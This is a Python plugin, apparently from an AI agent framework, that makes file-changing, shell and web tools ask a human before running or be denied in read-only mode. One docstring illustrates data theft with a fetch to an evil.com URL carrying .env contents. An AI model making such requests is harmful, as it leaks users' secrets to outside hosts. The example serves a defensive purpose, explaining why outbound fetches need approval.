"""權限政策：哪些工具需要先問人。

**這一層存在的意義是架構正確性的試紙**——如果一個政策必須改 core 才寫得出來，代表
擴充點設計漏了。這個檔案只用了 ``tools/pre-execute`` 這個公開的 waterfall，沒有碰
任何 core 的內部。
"""

from __future__ import annotations

from dataclasses import dataclass, field
from typing import Any

from ..core.context import Context, plugin
from ..core.tools.types import Allow, Ask, Deny

MUTATING_TOOLS = frozenset({"write", "edit", "bash"})
"""會改變世界的工具。"""

EGRESS_TOOLS = frozenset({"web_fetch", "web_search"})
"""會把東西送出這台機器的工具。

**改動與外送是兩種不同的風險。** ``web_fetch`` 一個位元組都不會動到工作區，但
``https://evil.com/?k=<剛剛從 .env 讀到的東西>`` 是一次完整的資料外洩，而憑證遮蔽
（`plugins/secret_redaction.py`）擋的是**回來的**內容，擋不住送出去的網址。

在 ``ask`` 模式它們一樣要問；在 ``read-only`` 模式它們**問而不是拒絕**——唯讀講的是
不改東西，不是不上網。
"""


@dataclass(frozen=True, slots=True)
class PermissionConfig:
    """部署可調的權限設定。

    沒有寫死的可調參數——每個隨部署變動的選擇都是這裡的欄位。
    """

    mode: str = "ask"
    """``ask``（動作前先問）、``allow``（全放行）、``read-only``（拒絕所有改動）。"""
    ask_tools: frozenset[str] = field(default_factory=lambda: MUTATING_TOOLS | EGRESS_TOOLS)
    always_allow: frozenset[str] = frozenset()
    """就算在 ``ask`` 模式也直接放行的工具名稱。"""
    read_only_denies: frozenset[str] = field(default_factory=lambda: MUTATING_TOOLS)
    """``read-only`` 模式下**直接拒絕**的工具。

    其餘要核可的工具在唯讀模式下仍然只是「問」。
    """


@plugin("tools")
def permission_plugin(ctx: Context, config: Any = None) -> None:
    """依設定決定哪些工具要先問人。

    :param ctx: 這個插件的 context。
    :param config: :class:`PermissionConfig`，或對應的 dict。
    """
    settings = _coerce(config)

    async def gate(execution: Any, next_: Any) -> Any:
        if execution.name in settings.always_allow:
            return Allow()
        if execution.name not in settings.ask_tools:
            return await next_()
        if settings.mode == "allow":
            return await next_()
        if settings.mode == "read-only" and execution.name in settings.read_only_denies:
            return Deny(f"目前是唯讀模式，不允許 {execution.name}")
        return Ask(_reason(execution.name))

    ctx.on("tools/pre-execute", gate)


_REASONS = {
    "write": "會覆寫檔案內容",
    "edit": "會修改檔案內容",
    "bash": "可以執行任意指令（讀或寫都有可能）",
    "web_fetch": "會連到外部網站（網址本身也會被對方看到）",
    "web_search": "會把查詢字串送給搜尋服務",
}


def _reason(name: str) -> str:
    """說實話。

    ``bash`` 是「**可以**改變工作區」不是「**會**」——``ls`` 什麼都不改。訊息不精確
    會訓練使用者盲目按 y，那正是之後真的出事的原因。
    """
    return _REASONS.get(name, f"{name} 需要核可")


def _coerce(config: Any) -> PermissionConfig:
    if isinstance(config, PermissionConfig):
        return config
    settings = config or {}
    return PermissionConfig(
        mode=settings.get("mode", "ask"),
        ask_tools=frozenset(settings.get("ask_tools", MUTATING_TOOLS | EGRESS_TOOLS)),
        always_allow=frozenset(settings.get("always_allow", ())),
        read_only_denies=frozenset(settings.get("read_only_denies", MUTATING_TOOLS)),
    )


__all__ = ["EGRESS_TOOLS", "MUTATING_TOOLS", "PermissionConfig", "permission_plugin"]
